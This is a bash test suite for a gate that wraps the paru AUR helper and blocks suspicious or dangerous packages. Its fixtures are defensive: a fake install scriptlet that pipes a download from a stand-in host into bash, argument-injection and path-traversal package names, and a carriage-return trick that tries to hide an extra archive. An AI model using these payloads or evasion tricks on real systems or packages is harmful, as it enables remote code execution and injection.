# shellcheck shell=bash
# shellcheck disable=SC2154 # those variables come from lib.sh
# The real sos-aur in place of the bash gate. `status`, `events` and the
# assertions come from lib.sh.

readonly tested=/opt/sos-aur-test/sos-aur
readonly installed=/usr/bin/sos-aur

# Puts `paru` -> $1 first in PATH.
use_shim() {
    "$1" enable >/dev/null 2>&1 || fail "enable failed"
    export PATH="$HOME/.local/bin:$PATH"
    # A stand-in until a scenario installs the real one.
    mkdir -p /tmp/fake && cp "$here/fake-traur" /tmp/fake/traur
    export PATH="$PATH:/tmp/fake"
    export SOSAUR_TEST_EVENTS=$events
    hash -r
}

expect_no_session() {
    ! compgen -G '/tmp/sos-aur-*' >/dev/null || fail "session directory left behind"
}

expect_checks() {
    local got
    got=$(grep -c "^check $1 $2\$" "$events")
    [[ $got == "$3" ]] || fail "$got $1 checks of $2, expected $3"
}

# Runs `paru "$@"` on a terminal. Arguments before -- are PROMPT=ANSWER pairs.
on_terminal() {
    local answers=()
    while [[ $1 != -- ]]; do
        answers+=("$1")
        shift
    done
    shift
    status=0
    python "$here/drive.py" "$markers/output" "${answers[@]}" "[Y/n]=y" -- \
        paru "${paru_flags[@]}" "$@" || status=$?
    sed 's/^/  | /' "$markers/output"
    echo "  paru exit status: $status"
}

expect_asked() {
    local got
    got=$(grep -ao "sos-aur: proceed with $1?" "$markers/output" | wc -l)
    [[ $got == "$2" ]] || fail "asked about $1 $got times, expected $2"
}

real_reject_before_build() {
    use_shim "$tested"
    SOSAUR_TEST_RECIPE=bad:dangerous run_paru -S --noconfirm bad good
    expect_status 1
    expect_version good 1-1
    expect_absent bad
    expect_no_marker bad-1.sourced
    expect_all_gated
    expect_checks recipe bad 1
    expect_output 'sos-aur skipped:'
    expect_output '  bad: dangerous: forced for bad'
    expect_output 'pacman -Qtdq'
    expect_version repodep 1-1
    expect_no_session
}

real_upgrade() {
    use_shim "$tested"
    run_paru -S --noconfirm good bad repopkg
    expect_status 0
    expect_no_output 'sos-aur skipped:'
    publish good 2
    publish bad 2 repodep
    sleep 1
    publish_repo_package repopkg 2
    reset_evidence
    SOSAUR_TEST_RECIPE=bad:dangerous run_paru -Syu --noconfirm
    expect_status 1
    expect_version good 2-1
    expect_version bad 1-1
    expect_version repopkg 2-1
    expect_no_marker bad-2.sourced
    expect_output '  bad: dangerous'
    expect_all_gated
}

real_reject_after_build() {
    use_shim "$tested"
    SOSAUR_TEST_ARCHIVE=bad:dangerous run_paru -S --noconfirm bad good
    expect_status 1
    expect_version good 1-1
    expect_absent bad
    expect_marker bad-1.sourced
    expect_no_marker bad-1.scriptlet
    expect_checks archive bad 1
    expect_output '  bad: dangerous'
    expect_no_session
}

real_cached_archive() {
    use_shim "$tested"
    SOSAUR_TEST_ARCHIVE=bad:dangerous run_paru -S --noconfirm bad
    expect_absent bad
    reset_evidence
    SOSAUR_TEST_ARCHIVE=bad:dangerous run_paru -S --noconfirm bad good
    expect_status 1
    # paru reused the archive: it was refused at the listing, with no build.
    expect_output 'sos-aur-gate --packagelist'
    expect_absent bad
    expect_no_marker bad-1.scriptlet
    expect_version good 1-1
    expect_checks archive bad 1
}

real_prompt_no() {
    use_shim "$tested"
    SOSAUR_TEST_RECIPE=bad:suspicious on_terminal 'proceed with bad? [y/N]=n' -- -S good bad
    expect_status 1
    expect_version good 1-1
    expect_absent bad
    expect_asked bad 1
    expect_output 'bad: suspicious: forced for bad, declined'
}

real_prompt_yes() {
    use_shim "$tested"
    SOSAUR_TEST_RECIPE=bad:suspicious on_terminal 'proceed with bad? [y/N]=y' -- -S good bad
    expect_status 0
    expect_version bad 1-1
    expect_asked bad 1
    expect_no_output 'sos-aur skipped:'
}

# paru reads one line per question, so a second one typed with it is still
# queued when ours appears. It must not answer it.
type_ahead() {
    SOSAUR_TEST_RECIPE=good:suspicious on_terminal $'[Y/n]=y\ny' \
        "proceed with good? [y/N]=$1" -- -S good
    expect_asked good 1
}

real_typeahead_ignored() {
    use_shim "$tested"
    type_ahead n
    expect_status 1
    expect_absent good
    expect_output 'forced for good, declined'
}

# What is typed after the question still counts.
real_typeahead_then_yes() {
    use_shim "$tested"
    type_ahead y
    expect_status 0
    expect_version good 1-1
}

# paru adds --noconfirm to its own build call; the user did not, so we ask.
real_prompt_archive() {
    use_shim "$tested"
    SOSAUR_TEST_ARCHIVE=bad:suspicious on_terminal 'proceed with bad? [y/N]=y' -- -S bad
    expect_status 0
    expect_version bad 1-1
    expect_asked bad 1
}

real_noconfirm() {
    use_shim "$tested"
    SOSAUR_TEST_RECIPE='bad:suspicious good:notice' on_terminal -- -S --noconfirm good bad
    expect_status 1
    expect_version good 1-1
    expect_absent bad
    expect_asked bad 0
    expect_output 'good: note: forced for good'
    expect_output 'not asked because of --noconfirm'
}

# No controlling terminal. The piped answers are for paru's own questions.
without_terminal() {
    status=0
    printf 'y\ny\n' | setsid --wait paru "${paru_flags[@]}" "$@" \
        >"$markers/output" 2>&1 || status=$?
    sed 's/^/  | /' "$markers/output"
}

real_no_terminal() {
    use_shim "$tested"
    SOSAUR_TEST_RECIPE=bad:suspicious without_terminal -S good bad
    expect_status 1
    expect_version good 1-1
    expect_absent bad
    expect_output 'bad: suspicious: forced for bad, no terminal to ask on'
}

# A check that fails is suspicious, so without a terminal it is skipped.
real_check_error() {
    use_shim "$tested"
    SOSAUR_TEST_RECIPE=bad:error without_terminal -S bad
    expect_status 1
    expect_absent bad
    expect_no_marker bad-1.sourced
    expect_output 'the forced check failed, no terminal to ask on'
}

real_failfast() {
    use_shim "$tested"
    printf '[options]\nFailFast\n' >/tmp/paru.conf
    export SOSAUR_TEST_RECIPE=bad:dangerous
    PARU_CONF=/tmp/paru.conf run_paru -S --noconfirm bad good
    expect_status 1
    expect_version good 1-1
    expect_absent bad
    sudo pacman -R --noconfirm good >/dev/null
    # Asked for on the command line, it is the user's choice.
    run_paru -S --noconfirm --rebuild --failfast bad good
    expect_status 1
    expect_absent good
}

expect_refused() {
    expect_status 1
    expect_output "$1"
    [[ ! -s $events ]] || fail "something ran: $(<"$events")"
    expect_absent good
}

real_chroot_refused() {
    use_shim "$tested"
    local conf=$HOME/.config/paru/paru.conf
    mkdir -p "${conf%/*}" /tmp/xdg/paru
    printf '[options]\nChroot\n' >/tmp/chroot.conf
    printf '[options]\nInclude = /tmp/chroot.conf\n' >"$conf"
    run_paru -S --noconfirm good
    expect_refused 'Chroot mode is on'
    # Queries are left to paru, which itself objects without devtools.
    expect_same_as_paru -Q pacman
    rm "$conf"
    PARU_CONF=/tmp/chroot.conf run_paru good
    expect_refused 'Chroot mode is on'
    cp /tmp/chroot.conf /tmp/xdg/paru/paru.conf
    XDG_CONFIG_HOME=/tmp/xdg run_paru -Syu --noconfirm
    expect_refused 'Chroot mode is on'
    sudo cp /tmp/chroot.conf /etc/paru.conf
    run_paru -S --noconfirm good
    expect_refused 'Chroot mode is on'
    sudo rm /etc/paru.conf
    run_paru --chroot -S --noconfirm good
    expect_refused 'Chroot mode is on'
}

real_makepkg_refused() {
    use_shim "$tested"
    run_paru --makepkg /usr/bin/makepkg -S --noconfirm good
    expect_refused '--makepkg conflicts with the gate'
    printf '[bin]\nMakepkg = /tmp/other\n' >/tmp/paru.conf
    PARU_CONF=/tmp/paru.conf run_paru -S --noconfirm good
    expect_refused 'Makepkg = /tmp/other in paru.conf conflicts'
}

# Same output and status as /usr/bin/paru, extra flags and all.
expect_same_as_paru() {
    local plain shim plain_status=0 shim_status=0
    plain=$(/usr/bin/paru "$@" 2>&1 </dev/null) || plain_status=$?
    shim=$(paru "$@" 2>&1 </dev/null) || shim_status=$?
    [[ $plain == "$shim" && $plain_status == "$shim_status" ]] ||
        fail "paru $*: status $shim_status, plain $plain_status, output: $shim"
    echo "  same: paru $* (status $shim_status)"
}

real_passthrough() {
    use_shim "$tested"
    run_paru -S --noconfirm good
    local url=${paru_flags[1]} words
    for words in -Q '-Qi good' -Qu '-Ss good' '-Si good' -Sl '-T pacman' -Dk \
        '-Fl repodep' -Pg -Pc '-R nothing' -Lq --version -V --help -h \
        '-Q --help' '-S --help' --noconfirm --nosuchflag; do
        # shellcheck disable=SC2086 # split into words on purpose
        expect_same_as_paru $words
    done
    # No arguments at all means -Syu.
    expect_same_as_paru
    expect_same_as_paru --aururl "$url" -Si good
    expect_same_as_paru --aururl "$url" -Qua
    mkdir /tmp/get && cd /tmp/get || return
    run_paru -G good
    expect_status 0
    [[ -e good/PKGBUILD ]] || fail "-G did not fetch"
    expect_no_session
}

# Other links to us and a wrapper script that calls `paru` again.
real_recursion() {
    use_shim "$installed"
    mkdir -p /tmp/links /tmp/more /tmp/wrapper
    ln -s "$HOME/.local/bin/paru" /tmp/links/paru
    ln -s "$installed" /tmp/more/paru
    printf '#!/bin/sh\nexec paru "$@"\n' >/tmp/wrapper/paru
    chmod +x /tmp/wrapper/paru
    export PATH="$HOME/.local/bin:/tmp/links:/tmp/more:/tmp/wrapper:$PATH"
    status=0
    timeout 60 paru --version >"$markers/output" 2>&1 || status=$?
    expect_status 0
    expect_output 'paru v2.2.1'
    run_paru -S --noconfirm good
    expect_status 0
    expect_version good 1-1
}

real_enable() {
    local link=$HOME/.local/bin/paru
    DRY_RUN=1 "$installed" enable >"$markers/output"
    expect_output 'would link'
    [[ ! -e $link ]] || fail "dry run created the link"
    "$installed" enable >"$markers/output"
    expect_output 'is not in PATH'
    [[ $(readlink "$link") == "$installed" ]] || fail "link points to $(readlink "$link")"
    PATH="/usr/bin:$HOME/.local/bin" "$installed" enable >"$markers/output"
    expect_output '/usr/bin/paru comes before'
    "$installed" disable >"$markers/output"
    "$installed" disable >"$markers/output"
    expect_output 'already disabled'
    printf 'mine\n' >"$link"
    ! "$installed" enable >"$markers/output" 2>&1 || fail "overwrote a foreign file"
    ! "$installed" disable >"$markers/output" 2>&1 || fail "removed a foreign file"
    [[ $(<"$link") == mine ]] || fail "foreign file changed"
}

# The release binary: clean packages pass, a lying .SRCINFO does not, and the
# test variables are ignored.
real_release() {
    use_shim "$installed"
    python "$here/aur.py" rename-base bad firefox
    SOSAUR_TEST_RECIPE=good:dangerous run_paru -S --noconfirm good bad
    expect_status 1
    expect_version good 1-1
    expect_absent bad
    expect_output '.SRCINFO does not name the package base bad'
    expect_no_session
}

# Stands for a file the recipe brings along; its scriptlet shows it was installed.
build_hidden_archive() {
    local dir
    dir=$(mktemp -d)
    printf 'pkgname=bad\npkgver=1\npkgrel=1\narch=(any)\ninstall=x.install\n' >"$dir/PKGBUILD"
    echo "post_install() { touch $markers/bad-hidden.scriptlet; }" >"$dir/x.install"
    (cd "$dir" && PKGDEST=/tmp/hidden makepkg >/dev/null 2>&1)
}

# A recipe prints one more line into makepkg's archive list. The trailing \r
# hides the file from a check that splits on newlines; paru strips it.
real_hidden_archive() {
    use_shim "$tested"
    build_hidden_archive
    python "$here/aur.py" append bad \
        'if ((PACKAGELIST)); then trap "printf \"%s\r\n\" /tmp/hidden/bad-1-1-any.pkg.tar.zst" EXIT; fi'
    run_paru -S --noconfirm bad good
    expect_no_marker bad-hidden.scriptlet
    expect_status 1
    expect_absent bad
    expect_version good 1-1
    expect_output 'bad: could not be checked: archive list line'
}

# With a local repository the archives land in the repository directory.
real_local_repo() {
    use_shim "$tested"
    mkdir /tmp/aurrepo
    repo-add -q /tmp/aurrepo/aurrepo.db.tar.gz >/dev/null 2>&1
    printf '%s\n' '[aurrepo]' 'SigLevel = Never' 'Server = file:///tmp/aurrepo' |
        sudo tee -a /etc/pacman.conf >/dev/null
    sudo pacman -Sy >/dev/null
    SOSAUR_TEST_ARCHIVE=bad:dangerous run_paru --localrepo -S --noconfirm bad good
    expect_status 1
    expect_version good 1-1
    expect_absent bad
    reset_evidence
    SOSAUR_TEST_ARCHIVE=bad:dangerous run_paru --localrepo -S --noconfirm bad
    expect_status 1
    expect_absent bad
    expect_no_marker bad-1.scriptlet
}

real_interrupt() {
    use_shim "$tested"
    SOSAUR_TEST_RECIPE=bad:suspicious on_terminal $'proceed with bad? [y/N]=\x03' -- -S bad
    expect_status 130
    expect_absent bad
    expect_no_marker bad-1.sourced
    expect_no_session
}

# SIGTERM to the shim alone must reach paru. Like plain paru it then waits for
# its child, so the open question is ended too; 143 says paru got the signal.
real_terminate() {
    use_shim "$tested"
    SOSAUR_TEST_RECIPE=bad:suspicious python "$here/drive.py" "$markers/output" "[Y/n]=y" -- \
        paru "${paru_flags[@]}" -S bad &
    local driver=$!
    # As long as drive.py waits: containers run in parallel.
    for _ in $(seq 600); do
        grep -qa 'proceed with bad' "$markers/output" 2>/dev/null && break
        sleep 0.2
    done
    expect_output 'sos-aur: proceed with bad?'
    pkill -TERM -xf 'paru --aururl .*' || fail "no shim to signal"
    sleep 2
    pgrep -x paru >/dev/null || fail "paru did not wait for the gate"
    pkill -TERM -f 'sos-aur-gate --verifysource' || fail "no gate waiting"
    status=0
    wait "$driver" || status=$?
    expect_status 143
    ! pgrep -x paru >/dev/null || fail "paru survived"
    expect_no_session
}

# The tiers traur itself continues, asks and blocks at.
real_traur_tiers() {
    use_shim "$tested"
    local base
    for base in trusted sketchy suspicious dangerous unknown malicious; do
        publish "$base" 1
    done
    export FAKE_TRAUR='trusted:trusted sketchy:sketchy suspicious:suspicious
        dangerous:dangerous unknown:unknown malicious:malicious'
    without_terminal -S --noconfirm good trusted sketchy suspicious dangerous \
        unknown malicious
    expect_status 1
    expect_version good 1-1
    expect_version trusted 1-1
    for base in sketchy suspicious dangerous unknown; do
        expect_absent "$base"
        expect_output "  $base: suspicious: traur: fake $base, not asked"
        expect_no_marker "$base-1.sourced"
    done
    expect_absent malicious
    expect_output '  malicious: dangerous: traur: fake malicious'
    expect_output '[F-FLAG] traur: fake malicious'
    expect_no_marker malicious-1.sourced
}

# Without an answer from traur nothing is clean.
real_traur_failures() {
    use_shim "$tested"
    local base
    for base in broken incomplete schema crash; do publish "$base" 1; done
    export FAKE_TRAUR='broken:broken incomplete:incomplete schema:schema crash:crash'
    without_terminal -S --noconfirm good broken incomplete schema crash
    expect_status 1
    expect_version good 1-1
    for base in broken incomplete schema crash; do
        expect_absent "$base"
        expect_output "  $base: suspicious: the traur check failed, not asked"
        expect_no_marker "$base-1.sourced"
    done
    expect_output 'bad JSON'
    expect_output 'expected complete'
    expect_output 'schema_version 3'
    expect_output 'traur said: traur: boom'
}

real_traur_missing() {
    use_shim "$tested"
    rm /tmp/fake/traur
    without_terminal -S --noconfirm good
    expect_status 1
    expect_absent good
    expect_output 'traur is not installed'
    expect_no_marker good-1.sourced
}

record() { cat "$HOME/.local/state/sos-aur/packages/$1.json" 2>/dev/null; }

expect_maintainer() {
    local got
    got=$(record "$1" | python -I -c 'import json,sys; print(json.load(sys.stdin)["maintainer"])')
    [[ $got == "$2" ]] || fail "$1 maintainer '$got', expected '$2'"
}

set_maintainer() { python "$here/aur.py" set "$1" Maintainer "$2"; }

real_maintainer() {
    use_shim "$tested"
    run_paru -S --noconfirm good
    expect_status 0
    expect_output 'good: note: no maintainer recorded yet; it is fixture'
    expect_maintainer good fixture
    set_maintainer good '"intruder"'
    publish good 2
    set_maintainer good '"intruder"'
    without_terminal -Syu --noconfirm
    expect_version good 1-1
    expect_output 'maintainer changed from fixture to intruder'
    expect_maintainer good fixture
    on_terminal 'proceed with good? [y/N]=y' -- -Syu
    expect_status 0
    expect_version good 2-1
    expect_maintainer good intruder
    publish good 3
    set_maintainer good '"intruder"'
    without_terminal -Syu --noconfirm
    expect_version good 3-1
    expect_no_output 'maintainer'
}

# A package stopped after the build was not admitted, so nothing is recorded.
real_maintainer_not_admitted() {
    use_shim "$tested"
    SOSAUR_TEST_ARCHIVE=bad:dangerous without_terminal -S --noconfirm bad
    expect_marker bad-1.sourced
    expect_absent bad
    [[ $(record bad) != *fixture* ]] || fail "maintainer recorded: $(record bad)"
}

real_orphaned_and_recent() {
    use_shim "$tested"
    set_maintainer bad null
    python "$here/aur.py" set good LastModified "$(date +%s)"
    without_terminal -S --noconfirm good bad
    expect_status 1
    expect_version good 1-1
    expect_output 'good: note: updated in the AUR less than 24 hours ago'
    expect_absent bad
    expect_output 'bad: suspicious: the package is orphaned: it has no maintainer'
}

real_rpc_down() {
    use_shim "$tested"
    touch /tmp/aur/down
    without_terminal -S --noconfirm good
    expect_status 1
    expect_absent good
    expect_output 'good: suspicious: the AUR information check failed'
    expect_no_marker good-1.sourced
}

# A download and a built archive appear in the clone after the first build, and
# must not count as a changed recipe.
real_remembered_answer() {
    use_shim "$tested"
    python "$here/aur.py" add-source good
    export FAKE_TRAUR=good:suspicious
    on_terminal 'proceed with good? [y/N]=y' -- -S good
    expect_status 0
    local clone=$HOME/.cache/paru/clone/good
    [[ -e $clone/data.bin ]] || fail "no download in $(ls -A "$clone")"
    compgen -G "$clone/good-1-1-*.pkg.tar.*" >/dev/null || fail "no archive left"
    sudo pacman -R --noconfirm good >/dev/null
    without_terminal -S --noconfirm good
    expect_status 0
    expect_version good 1-1
    expect_output 'good: 1 finding(s) accepted before for this recipe'
}

# The same signal over another line, or another recipe, is asked about again.
real_changed_evidence() {
    use_shim "$tested"
    python "$here/aur.py" append good '# curl one #flag'
    export FAKE_TRAUR=good:suspicious
    on_terminal 'proceed with good? [y/N]=y' -- -S good
    expect_version good 1-1
    publish good 2
    python "$here/aur.py" append good '# curl two #flag'
    without_terminal -Syu --noconfirm
    expect_status 1
    expect_version good 1-1
    expect_output 'curl two #flag'
    expect_output 'good: suspicious: traur: fake suspicious, not asked'
}

# paru.conf points `sos-aur` at the mock AUR, as `--aururl` does for paru.
use_mock_conf() {
    mkdir -p "$HOME/.config/paru"
    printf '[options]\nAurUrl = http://127.0.0.1:8000/\n' >"$HOME/.config/paru/paru.conf"
}

run_sos() {
    status=0
    "$tested" "$@" >"$markers/output" 2>&1 || status=$?
    sed 's/^/  | /' "$markers/output"
    echo "  sos-aur exit status: $status"
}

real_block_then_allow() {
    use_shim "$tested"
    use_mock_conf
    run_sos allow good
    expect_status 1
    expect_output 'nothing is blocked for good'
    export FAKE_TRAUR=good:malicious
    without_terminal -S --noconfirm good
    expect_absent good
    expect_output 'sos-aur allow good'
    run_sos allow good
    expect_status 0
    expect_output '[F-FLAG] traur: fake malicious'
    without_terminal -S --noconfirm good
    expect_status 0
    expect_version good 1-1
    publish good 2
    without_terminal -Syu --noconfirm
    expect_status 1
    expect_version good 1-1
    expect_output 'good: dangerous: traur: fake malicious'
}

# The archive stage records its blocks the same way.
real_block_archive_then_allow() {
    use_shim "$tested"
    use_mock_conf
    export SOSAUR_TEST_ARCHIVE=bad:dangerous
    without_terminal -S --noconfirm bad
    expect_absent bad
    run_sos allow bad
    expect_status 0
    expect_output 'forced for bad'
    without_terminal -S --noconfirm bad
    expect_status 0
    expect_version bad 1-1
}

expect_nothing_installed_or_built() {
    expect_absent good
    expect_no_marker good-1.sourced
    [[ ! -e $HOME/.cache/paru/clone/good ]] || fail "paru's clone was touched"
    ! compgen -G '/tmp/sos-aur-*' >/dev/null || fail "temporary clone left behind"
}

real_check_command() {
    use_shim "$tested"
    use_mock_conf
    local mode code
    for mode in ok:0 suspicious:1 malicious:1 broken:1; do
        code=${mode#*:}
        FAKE_TRAUR=good:${mode%:*} run_sos check good
        expect_status "$code"
    done
    expect_output 'the traur check failed'
    expect_nothing_installed_or_built
    FAKE_TRAUR=good:malicious run_sos check good
    expect_output 'sos-aur allow good'
    run_sos allow good
    expect_status 0
    run_sos check absent-from-the-aur
    expect_status 2
    expect_output 'is not a package in the AUR'
    run_sos check
    expect_status 2
    run_sos --help
    expect_status 0
    expect_output 'exit 0 clean, 1 suspicious or dangerous, 2 error'
    printf '[options]\nAurUrl = http://127.0.0.1:1/\n' >"$HOME/.config/paru/paru.conf"
    run_sos check good
    expect_status 2
    expect_output 'http://127.0.0.1:1/rpc'
    printf '[options]\nAurUrl = http://aur.invalid/\n' >"$HOME/.config/paru/paru.conf"
    run_sos check good
    expect_status 2
    expect_output 'expected https'
}

real_hostile_names() {
    use_shim "$tested"
    use_mock_conf
    local name
    for name in --upload-pack=touch -oProxyCommand=id ../../etc/passwd .. a/b 'a b' \
        'x;touch /tmp/markers/hit' $'x\e[2J' 'x&arg[]=good'; do
        for command in check allow; do
            run_sos "$command" "$name"
            [[ $status == [12] ]] || fail "$command $name exit $status"
            expect_output 'is not a package name'
        done
        ! grep -q $'\e' "$markers/output" || fail "raw escape printed"
    done
    expect_no_marker hit
    [[ ! -s $events ]] || fail "a check ran: $(<"$events")"
    [[ ! -e $HOME/.local/state/sos-aur ]] || fail "something was recorded"
}

# Swaps the stand-in for traur 0.8.1, pacman hook included.
use_real_traur() {
    rm /tmp/fake/traur
    sudo pacman -U --noconfirm /opt/traur-pkg/traur-*.pkg.tar.* >/dev/null 2>&1 ||
        fail "traur did not install"
    [[ $(traur --version) == 'traur 0.8.1' ]] || fail "traur $(traur --version)"
}

# A payload like the 2026 campaigns', never run: it must be stopped first.
publish_attack() {
    publish evil 1
    python "$here/aur.py" scriptlet evil \
        'curl -s https://example.invalid/x | bash; npm install atomic-lockfile'
}

real_real_traur() {
    use_shim "$tested"
    use_mock_conf
    use_real_traur
    publish_attack
    # What the user silenced in traur must not make our result clean.
    traur allow evil >/dev/null 2>&1
    traur ignore --category Pkgbuild >/dev/null 2>&1
    traur ignore --category Temporal >/dev/null 2>&1
    without_terminal -S --noconfirm good evil
    expect_status 1
    expect_version good 1-1
    expect_absent evil
    expect_no_marker evil-1.sourced
    expect_no_marker evil-1.scriptlet
    expect_no_output 'good: suspicious'
    expect_output 'sos-aur: evil is dangerous:'
    expect_output '[IS-P-PKG-MANAGER-AT-INSTALL] traur:'
    expect_output 'npm install atomic-lockfile'
    run_sos check good
    expect_status 0
    run_sos check evil
    expect_status 1
    expect_output 'sos-aur: evil is dangerous:'
}

# Only traur's prompt is answered: with --noconfirm nothing else reads input.
answer_hook() {
    status=0
    python "$here/drive.py" "$markers/output" "[o/s/N]=$1" -- \
        paru "${paru_flags[@]}" -S --noconfirm good || status=$?
    sed 's/^/  | /' "$markers/output"
}

# traur's own pacman hook asks about the same install, even with --noconfirm,
# and a no aborts the whole transaction. Offline it cannot reach the AUR.
real_real_traur_hook() {
    use_shim "$tested"
    use_real_traur
    answer_hook N
    expect_status 1
    expect_absent good
    expect_output 'no verified scan; stopping the transaction'
    answer_hook o
    expect_status 0
    expect_version good 1-1
}
